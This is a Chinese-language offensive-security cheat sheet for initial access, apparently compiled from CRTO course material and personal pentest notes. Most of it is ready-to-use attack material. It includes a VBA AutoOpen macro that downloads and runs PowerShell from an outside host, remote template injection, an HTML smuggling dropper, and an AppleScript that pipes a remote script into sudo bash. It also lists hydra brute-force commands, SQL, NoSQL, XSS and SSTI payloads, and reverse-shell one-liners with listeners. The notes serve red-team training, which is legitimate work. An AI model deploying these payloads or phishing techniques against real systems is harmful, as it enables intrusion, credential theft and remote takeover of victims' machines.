# 01 - 初始访问 (Initial Access)

> 来源: CRTO I Ch3-4, 个人笔记(钓鱼, web应用程序测试, 初级/高级渗透测试), 进攻辅助表(WEB.md)
> 目标: 外部侦察、初始突破、钓鱼攻击、Web应用攻击、初始访问方法论

---

## 1. 外部侦察 (External Reconnaissance)

### 1.1 侦察分类

侦察分为两大方面：

- **组织侦察**: 收集组织信息 — 人员(姓名/职位/技能)、组织结构、地点、业务关系
- **技术侦察**: 寻找系统 — 面向公众的网站、邮件服务器、远程访问方案、供应商/产品、防御产品(Web代理、邮件网关、防火墙、AV)

收集方式：

- **被动收集**: 依赖第三方来源 — Google、LinkedIn、Shodan、社交媒体，不主动接触目标网络
- **主动收集**: 直接接触目标组件 — 访问网站、端口扫描，风险更高，建议通过代理或VPN进行

### 1.2 DNS 记录侦察

```bash
# A记录查询
dig cyberbotic.io

# 子域名扫描
./dnscan.py -d cyberbotic.io

# 邮件安全验证 (SPF/DMARC/DKIM)
python3 spoofy.py -d cyberbotic.io
```

**发现的子域名示例**:
- `www.cyberbotic.io` — 主站 (可能被Cloudflare代理)
- `mail.cyberbotic.io` — 邮件服务器 (OWA Exchange)
- `autodiscover.cyberbotic.io` — Office 365 自动发现

**关键注意**:
- Cloudflare等CDN代理会隐藏真实Web服务器IP
- SaaS产品需要DNS记录指向服务(如Office 365)
- 弱SPF/DMARC/DKIM配置可能允许伪造邮件

### 1.3 Google Dorks

| 操作符 | 用途 | 示例 |
|--------|------|------|
| `site:` | 限制搜索结果到特定网站 | `site:apple.com` |
| `intitle:` | 标题中包含指定词 | `intitle:admin` |
| `inurl:` | URL中包含指定词 | `inurl:admin` |
| `intext:` | 正文中包含指定词 | `intext:password` |
| `filetype:` | 指定文件类型 | `filetype:pdf` |
| `-` | 排除短语 | `site:apple.com -www -support` |
| `数字范围` | 搜索数字范围 | `2020..2022` |

**常用Dork组合**:
```
site:target.com filetype:pdf intitle:confidential
site:target.com inurl:admin
filetype:log "password" site:target.com
intitle:"index of" "backup" site:target.com
```

### 1.4 社交媒体侦察

- **LinkedIn**: 员工信息、技能、技术栈、组织结构
- **hunter.io**: 发现企业邮件格式 `{f}{last}@company.com`
- **namemash.py**: 将全名转换为可能的用户名排列
- 交叉链接社交媒体资料(Twitter/Facebook/Instagram)

### 1.5 自动化工具

```bash
# 内容发现
ffuf -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -u http://target/FUZZ
gobuster dir --url http://target/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt

# 历史页面
./waybackurls target.com

# GitHub搜索 — 可能泄露源码、密码
```

---

## 2. 初始突破方法

### 2.1 密码喷洒 (Password Spraying)

针对多个账户尝试少量常见密码，避免账户锁定。

**常见密码模式**:
- `MonthYear` (August2019)
- `SeasonYear` (Summer2019)
- `DayDate` (Tuesday6)

**工具**:
- **MailSniper**: PowerShell工具，针对Exchange/OWA
- **SprayingToolkit**: Office 365密码喷洒

```powershell
# 枚举域名NetBIOS名称
Get-DomainNetBIOSName

# 枚举OWA域名
Invoke-DomainHarvestOWA -ExchHostname mail.cyberbotic.io

# 用户名枚举 (定时攻击)
Invoke-UsernameHarvestOWA -ExchHostname mail.cyberbotic.io -UserList users.txt

# 密码喷洒
Invoke-PasswordSprayOWA -ExchHostname mail.cyberbotic.io -UserList valid_users.txt -Password Summer2022
```

**OPSEC注意**: 密码喷洒会产生大量认证失败日志，可能触发域锁定策略。

### 2.2 Exchange 内部钓鱼

获取邮箱访问后的攻击路径：
1. 搜索含敏感信息的邮件(文档、凭据)
2. 以被入侵用户身份向同事发送钓鱼邮件
3. 下载收件箱文档 → 后门处理(宏) → 回复发送
4. 下载全局地址列表(GAL)扩展目标范围

### 2.3 VBA 宏攻击

```vba
Sub AutoOpen()
    Dim Shell As Object
    Set Shell = CreateObject("wscript.shell")
    Shell.Run "powershell.exe -nop -w hidden -c ""IEX (New-Object Net.WebClient).DownloadString('http://nickelviper.com/a')"""
End Sub
```

**文档准备步骤**:
1. 创建宏 → 使用 `AutoOpen` 名称自动触发
2. 用 Beacon PowerShell payload替换测试命令
3. 文档检查 → 删除个人信息防止元数据泄露
4. 保存为 `.doc` 格式 (97-2003)，避免 `.docm` 的宏警告图标

**MOTW (Mark of the Web)**:
- 通过浏览器下载的文件会被标记区域标识符
- 区域: 0=本地, 1=Intranet, 2=受信任站点, 3=Internet, 4=受限站点
- MOTW触发额外安全审查(受保护视图、SmartScreen)
- **内部发送的附件不标记MOTW** — 利用已入侵邮箱发送

### 2.4 远程模板注入 (Remote Template Injection)

1. 创建含宏的Word模板 `.dot`
2. 托管模板到可控服务器
3. 修改 `settings.xml.rels` 中Target指向恶意模板URL
4. 发送良性`.docx`文档，打开后加载远程模板

```xml
<!-- 修改前 -->
Target="file:///C:\Users\...\template.dot"
<!-- 修改后 -->
Target="http://nickelviper.com/template.dot"
```

**自动化工具**: [remoteinjector](https://github.com/JohnWoodman/remoteinjector)

### 2.5 HTML 走私 (HTML Smuggling)

使用JavaScript在浏览器中构造payload下载，绕过邮件/Web网关的内容过滤。

```html
<html>
<body>
<script>
var b64 = "base64编码的payload内容...";
// JavaScript使用blob和click自动下载
var blob = new Blob([atob(b64)], {type: 'application/octet-stream'});
var url = URL.createObjectURL(blob);
var a = document.createElement('a');
a.href = url;
a.download = 'document.doc';
a.click();
</script>
</body>
</html>
```

**Payload编码**:
```bash
base64 -w0 payload.doc > encoded.txt
```

---

## 3. 钓鱼攻击

### 3.1 钓鱼邮件设计原则

1. **HTML模板**: 使用预制的Office 365/企业邮件HTML模板，提高逼真度
2. **命名 & 主题**: 使用业务相关主题 (产品报告、发票、HR通知)
3. **文件托管选择**:
   - 内部邮箱附件 (无MOTW) — 最优
   - OneDrive/SharePoint链接 — 域名可信
   - 自定义域名 — 需合理伪装

### 3.2 Mac 钓鱼脚本

```applescript
on run {input, parameters}
    set unixDesktopPath to POSIX path of "/System/Library/User Template/"
    set quotedUnixDesktopPath to quoted form of unixDesktopPath
    set fromUnix to do shell script "curl -A O -o - http://xxx:xxx/xxx.sh | sudo bash -s " & quotedUnixDesktopPath with administrator privileges
    return input
end run
```

### 3.3 钓鱼方法论

| 阶段 | 操作 |
|------|------|
| 目标枚举 | LinkedIn/Google收集目标信息、邮件格式 |
| 基础设施 | 域名注册、C2配置、邮箱准备 |
| 载荷准备 | 木马文档(宏/模板注入/DDE)、HTML走私 |
| 投递 | 内部鱼叉、外部鱼叉、批量喷洒 |
| 持久化 | 获得Beacon后立即安装持久化机制 |

---

## 4. Web应用攻击

### 4.1 信息收集

```bash
# 全端口扫描
sudo autorecon -vv {target_ip}
rustscan -t 4000 --tries 3 --ulimit 5000 -a {target_ip} -- -A -T4
nmap -A -T4 -p- {target_ip}

# 服务枚举
nmap -sT -sC -sV -O -p80,443,8080 {target_ip}
nmap --script=vuln -p80 {target_ip}

# SMB枚举
enum4linux-ng -t 10 -A -C {target_ip}
smbmap -H {target_ip}

# SNMP
snmpbulkwalk -c public -v2c {target_ip} .
```

### 4.2 认证攻击

**爆破工具**:
```bash
# SSH
hydra -L user.txt -P pass.txt ssh://{target_ip}

# HTTP表单
hydra -L user.txt -P pass.txt {target_ip} http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid"

# RDP
hydra -L user.txt -P pass.txt rdp://{target_ip}

# FTP
hydra -L user.txt -P pass.txt ftp://{target_ip} -t 4
```

**密码重置漏洞**:
- 可预测的令牌
- 令牌过期时间过长
- 安全问题验证不足
- 信息泄露(用户名枚举)

### 4.3 SQL注入

**注入分类**:
- 报错注入: `AND 1=CONVERT(int, (SELECT @@version))`
- 联合注入: `UNION ALL SELECT username, password FROM admin`
- 布尔注入: `AND 1=1` vs `AND 1=2`
- 时间盲注: `IF (1=1) WAITFOR DELAY '00:00:05'--`
- 堆叠注入: `SELECT * FROM users; SELECT * FROM passwd`

**WAF绕过**:
- 注释绕过引号: `admin'--` → `admin--`
- CONCAT编码: `'admin'` → `CONCAT(0x61, 0x64, 0x6d, 0x69, 0x6e)`
- URL编码、十六进制编码

### 4.4 NoSQL注入

**MongoDB示例**:
```
# 绕过登录
user[$ne]=xxxx&pass[$ne]=yyyy

# 排除用户登录
user[$nin][]=admin&pass[$ne]=yyyy

# 提取密码长度
user=admin&pass[$regex]=^.{7}$

# 逐字符提取密码
user=admin&pass[$regex]=^c....$
```

### 4.5 XSS (跨站脚本)

**三种类型**: 反射型、存储型、DOM型

**Payload测试**:
```html
"> <script>alert(document.cookie)</script>
';alert(document.cookie)//
<IMG SRC="jav&#x09;ascript:alert('XSS');">
<details open ontoggle="alert('xss');">
```

**XSS影响**: 会话劫持、钓鱼凭据、内容篡改、数据窃取、恶意软件分发

### 4.6 CSRF (跨站请求伪造)

利用已认证用户的身份发起恶意请求。防护: CSRF Token、SameSite Cookie、Referer校验。

### 4.7 模板注入 (SSTI)

| 引擎 | 测试Payload | 利用 |
|------|------------|------|
| Jinja2 (Python) | `{{7*7}}` → 49 | `{{"".__class__.__mro__[1].__subclasses__()...}}` |
| Twig (PHP) | `{{7*7}}` → 7777777 | |
| Pug/Jade (NodeJS) | `#{7*7}` → 49 | `#{root.process.mainModule.require('child_process').spawnSync('ls').stdout}` |
| Smarty (PHP) | `{'Hello'\|upper}` → HELLO | `{system("ls")}` |

**自动化**: [SSTImap](https://github.com/vladko312/SSTImap)

### 4.8 反序列化攻击

**识别方法**:
- 访问源码: 搜索 `serialize()`, `unserialize()`, `pickle.loads()`
- Cookies检查: Base64编码 → 解码检测序列化格式
- ASP.NET ViewState: `__VIEWSTATE` 字段
- 文件名末尾附加 `~` 获取备份文件
- 错误信息分析

### 4.9 其他Web攻击

- **SSRF**: 利用服务器端请求访问内部资源
- **文件包含/路径遍历**: LFI/RFI
- **条件竞争**: 利用TOCTOU漏洞
- **请求走私**: CL/TE走私 (Content-Length vs Transfer-Encoding)
- **原型污染**: JavaScript原型链污染
- **LDAP注入**: 目录服务注入
- **ORM注入**: 危险方法拼接SQL (whereRaw, DB::raw等)

---

## 5. 初始访问方法论

### 5.1 初级渗透流程

1. **内容发现**: robots.txt → favicon → sitemap.xml → HTTP头 → Google Dorks
2. **技术识别**: Wappalyzer → 服务器响应头 → 文件扩展名
3. **子域名枚举**: SSL证书透明度 → DNS暴力破解 → 搜索引擎
4. **目录扫描**: ffuf / gobuster / dirb
5. **S3 Buckets**: `{name}-assets`, `{name}-www`, `{name}-public`
6. **Wayback Machine**: 历史页面 → 可能仍有活跃的旧路径

### 5.2 高级渗透流程

1. **自动化侦察**: autorecon → nmap全端口
2. **服务爆破**: hydra (SSH/RDP/FTP/MySQL/HTTP表单)
3. **漏洞利用**: SQL注入 → RCE → 反连shell
4. **权限提升**: 见 `04-privilege-escalation.md`
5. **横向移动**: 见 `06-lateral-movement.md`

### 5.3 反连Shell速查

```bash
# Bash
/bin/bash -c "/bin/bash -i >& /dev/tcp/{source_ip}/8085 0>&1"

# PowerShell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{source_ip}',8085);..."

# MSFVenom (Linux)
msfvenom -p linux/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f elf -o rev.elf

# MSFVenom (Windows)
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f exe -o rev.exe

# MSFVenom (DLL)
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f dll -o rev.dll

# MSFVenom (Service EXE)
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f exe-service -o s_rev.exe

# MSFVenom (MSI)
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f msi -o getAdmin.msi

# 监听器
stty raw -echo; (stty size; cat) | nc -lnvp 8085
msfconsole -x "use exploit/multi/handler; set PAYLOAD windows/x64/shell_reverse_tcp; set LHOST {source_ip}; set LPORT 8085; exploit"
```

### 5.4 隧道转发初始访问

```bash
# HTTP服务器
python3 -m http.server 80
python server.py --bind 0.0.0.0 80

# SSH隧道
ssh -N -R 9998 kali@{source_ip} -i id_rsa
ssh -N -L 0.0.0.0:4455:{target_ip}:445 clay64@{target_ip}
ssh -N -D 0.0.0.0:2080 clay64@{target_ip}

# Socat转发
socat -ddd TCP-LISTEN:2345,fork TCP:{target_ip}:5432
```

---

## 参考来源

- CRTO I Chapter 3: External Reconnaissance
- CRTO I Chapter 4: Initial Compromise
- 个人笔记: 钓鱼
- 个人笔记: web应用程序测试.md
- 个人笔记: 初级渗透测试.md
- 个人笔记: 高级渗透测试.md
- 进攻辅助表: WEB.md
